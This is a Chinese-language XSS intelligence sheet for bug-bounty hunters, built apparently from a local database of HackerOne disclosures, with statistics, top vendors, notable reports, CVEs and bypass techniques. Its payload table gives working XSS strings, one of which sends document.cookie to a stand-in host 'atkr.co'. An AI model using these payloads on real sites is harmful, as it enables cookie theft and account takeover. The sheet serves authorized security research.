# XSS跨站脚本 · HexBrain 实战情报

> 数据来源：HexBrain 本地库 `hexbrain.db`（HackerOne 公开披露快照，共 15,236 条报告、$5,039,453 赏金、1,811 条 CVE 中 1,781 条带 CISA KEV 标记）。
> 统计口径、已知脏字段与免责说明见合集根目录 [README.md](../README.md)；引用任何数字前请先用 `query_hexbrain.py` 复核。

## 同类报告规模

| 指标 | 数值 | 口径 |
|---|---|---|
| 同类公开报告 | 2,651 条 | 弱点字段或标题命中本技能关键词 |
| 累计赏金 | $618,865 | 同上 |
| 有赏金报告占比 | 63.6%（1,686 条） | 同上 |
| 单条平均赏金 | $367 | 仅计有赏金样本 |
| 涉及厂商 | 258 家 | 同上 |
| 上位类别报告 | 2,496 条 | XSS（2,496），类别口径，仅供横向对比 |

## 弱点分布（CWE 对齐，按报告数）

| # | 类别 | 弱点 | 报告数 | 累计赏金 |
|---|---|---|---|---|
| 1 | XSS | Cross-site Scripting (XSS) - Generic | 1,048 | $162,808 |
| 2 | XSS | Cross-site Scripting (XSS) - Reflected | 674 | $81,082 |
| 3 | XSS | Cross-site Scripting (XSS) - Stored | 663 | $276,520 |
| 4 | XSS | Cross-site Scripting (XSS) - DOM | 182 | $32,500 |
| 5 | XSS | Cross-Site Scripting (XSS) | 2 | $500 |
| 6 | XSS | Reflected XSS | 1 | — |

## 高产出厂商（同类报告数 Top）

| # | 厂商 | 报告数 | 累计赏金 |
|---|---|---|---|
| 1 | Mail.ru | 298 | $52,270 |
| 2 | U.S. Dept Of Defense | 263 | $483 |
| 3 | Shopify | 130 | $82,518 |
| 4 | Automattic | 60 | $82 |
| 5 | GitLab | 58 | $96,111 |
| 6 | Nextcloud | 57 | $2,399 |
| 7 | Uber | 56 | $69,287 |
| 8 | Node.js third-party modules | 50 | $103 |

## 代表案例（同类，按赏金 Top）

| # | 报告 | 厂商 | 严重度 | 赏金 | 票数 | 标题 |
|---|---|---|---|---|---|---|
| 1 | [510152](https://hackerone.com/reports/510152) | PayPal | 严重 | $20,000 | 2687 | Bypass for #488147 enables stored XSS on https://paypal.com/signin again |
| 2 | [488147](https://hackerone.com/reports/488147) | PayPal | 严重 | $18,900 | 685 | Stored XSS on https://paypal.com/signin via cache poisoning |
| 3 | [1212067](https://hackerone.com/reports/1212067) | GitLab | 严重 | $16,000 | 317 | Stored XSS in markdown via the DesignReferenceFilter |
| 4 | [1731349](https://hackerone.com/reports/1731349) | GitLab | 严重 | $13,950 | 295 | Stored XSS via Kroki diagram |
| 5 | [1578400](https://hackerone.com/reports/1578400) | GitLab | 严重 | $13,950 | 93 | New /add_contacts /remove_contacts quick commands susseptible to XSS from Customer Contact first |
| 6 | [1444682](https://hackerone.com/reports/1444682) | Shopify | 严重 | $9,400 | 240 | XSS at jamfpro.shopifycloud.com |
| 7 | [409850](https://hackerone.com/reports/409850) | Valve | 严重 | $7,500 | 499 | XSS in steam react chat client |
| 8 | [131450](https://hackerone.com/reports/131450) | Uber | 严重 | $7,500 | 223 | Stored XSS in developer.uber.com |
| 9 | [217739](https://hackerone.com/reports/217739) | Uber | 严重 | $6,000 | 107 | Stored XSS on any page in most Uber domains |
| 10 | [256152](https://hackerone.com/reports/256152) | Uber | 严重 | $6,000 | 51 | Possibility to inject a malicious JavaScript code in any file on tags.tiqcdn.com results in a st |

## 可复用的绕过手法

| 手法 | 针对防护 | 漏洞类型 | 厂商 | 赏金 | 原始报告 |
|---|---|---|---|---|---|
| JSONP Whitelist CSP Bypass | Content Security Policy | Cross-site Scripting | GitHub | $10,000 | [198249](https://hackerone.com/reports/198249) |
| Unicode Normalization WAF Bypass on Cloudflare | Web application firewalls | Cross-site Scripting | Shopify | $3,500 | [846338](https://hackerone.com/reports/846338) |

## 常见 payload 形态

| 分类 | 名称 | payload |
|---|---|---|
| XSS | DOM Clobbering window property | `<a id="CONFIG" href="cid:alert(1)"></a><form id="CONFIG"><input name="url" value="javascript:alert(1)"></form>` |
| xss | Details Ontoggle Auto-Trigger | `<details/open/ontoggle=confirm&#96;1&#96;>` |
| xss | Iframe Srcdoc Base64 Polyglot | `<iframe srcdoc="&lt;script&gt;fetch('//atkr.co?c='+document.cookie)&lt;/script&gt;">` |
| XSS | Polyglot XSS for Attributes and HTML | `jaVasCript:/*-/*&#96;/*\&#96;/*'/*"/**/(/* */onerror=alert(document.domain) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert(d` |
| XSS | SVG Animation Event Handler | `<svg><animate onbegin=alert(document.domain) attributeName=x dur=1s>` |
| xss | SVG Onload WAF Evasion | `<svg/onload=alert(document.domain)>` |

## 关联 CVE（含 CISA KEV 在野利用标记）

| CVE | 产品 | 标题 | KEV | EPSS |
|---|---|---|---|---|
| [CVE-2026-42897](https://nvd.nist.gov/vuln/detail/CVE-2026-42897) | Microsoft | Microsoft Exchange Server Cross-Site Scripting Vulnerability | 是 | 0.7066 |
| [CVE-2025-66376](https://nvd.nist.gov/vuln/detail/CVE-2025-66376) | Zimbra Collaboration Suite (ZCS) | Synacor Zimbra Collaboration Suite (ZCS) Cross-Site Scripting Vulnerability | 是 | 0.2023 |
| [CVE-2012-0767](https://nvd.nist.gov/vuln/detail/CVE-2012-0767) | Flash Player | Adobe Flash Player Cross-Site Scripting (XSS) Vulnerability | 是 | — |
| [CVE-2013-5223](https://nvd.nist.gov/vuln/detail/CVE-2013-5223) | DSL-2760U | D-Link DSL-2760U Gateway Cross-Site Scripting Vulnerability | 是 | — |
| [CVE-2014-2120](https://nvd.nist.gov/vuln/detail/CVE-2014-2120) | Adaptive Security Appliance (ASA) | Cisco Adaptive Security Appliance (ASA) Cross-Site Scripting (XSS) Vulnerability | 是 | — |
| [CVE-2018-19943](https://nvd.nist.gov/vuln/detail/CVE-2018-19943) | Network Attached Storage (NAS) | QNAP NAS File Station Cross-Site Scripting Vulnerability | 是 | — |
| [CVE-2018-19953](https://nvd.nist.gov/vuln/detail/CVE-2018-19953) | Network Attached Storage (NAS) | QNAP NAS File Station Cross-Site Scripting Vulnerability | 是 | — |
| [CVE-2018-6882](https://nvd.nist.gov/vuln/detail/CVE-2018-6882) | Zimbra Collaboration Suite (ZCS) | Synacor Zimbra Collaboration Suite (ZCS) Cross-Site Scripting (XSS) Vulnerabilit | 是 | — |
| [CVE-2019-18426](https://nvd.nist.gov/vuln/detail/CVE-2019-18426) | WhatsApp | WhatsApp Cross-Site Scripting Vulnerability | 是 | — |
| [CVE-2019-9978](https://nvd.nist.gov/vuln/detail/CVE-2019-9978) | Social Warfare Plugin | WordPress Social Warfare Plugin Cross-Site Scripting (XSS) Vulnerability | 是 | — |

## 使用边界与复跑方式

- 这些是**已披露、已被厂商收单**的公开案例，用于选点、构造验证思路与判断厂商在意什么，不能推断目标一定存在同类问题。

- 赏金高低反映厂商定价与资产位置（主站 vs 边缘资产），**不等于严重度**；把「高赏金」直接写成「高危」是常见的报告退单原因。

- 复跑与下钻：

```bash

python query_hexbrain.py class XSS --limit 20

python query_hexbrain.py weakness "cross-site scripting" --limit 20

python query_hexbrain.py cve "Cross-site Scripting" --limit 20

python query_hexbrain.py skill 06 --limit 20

```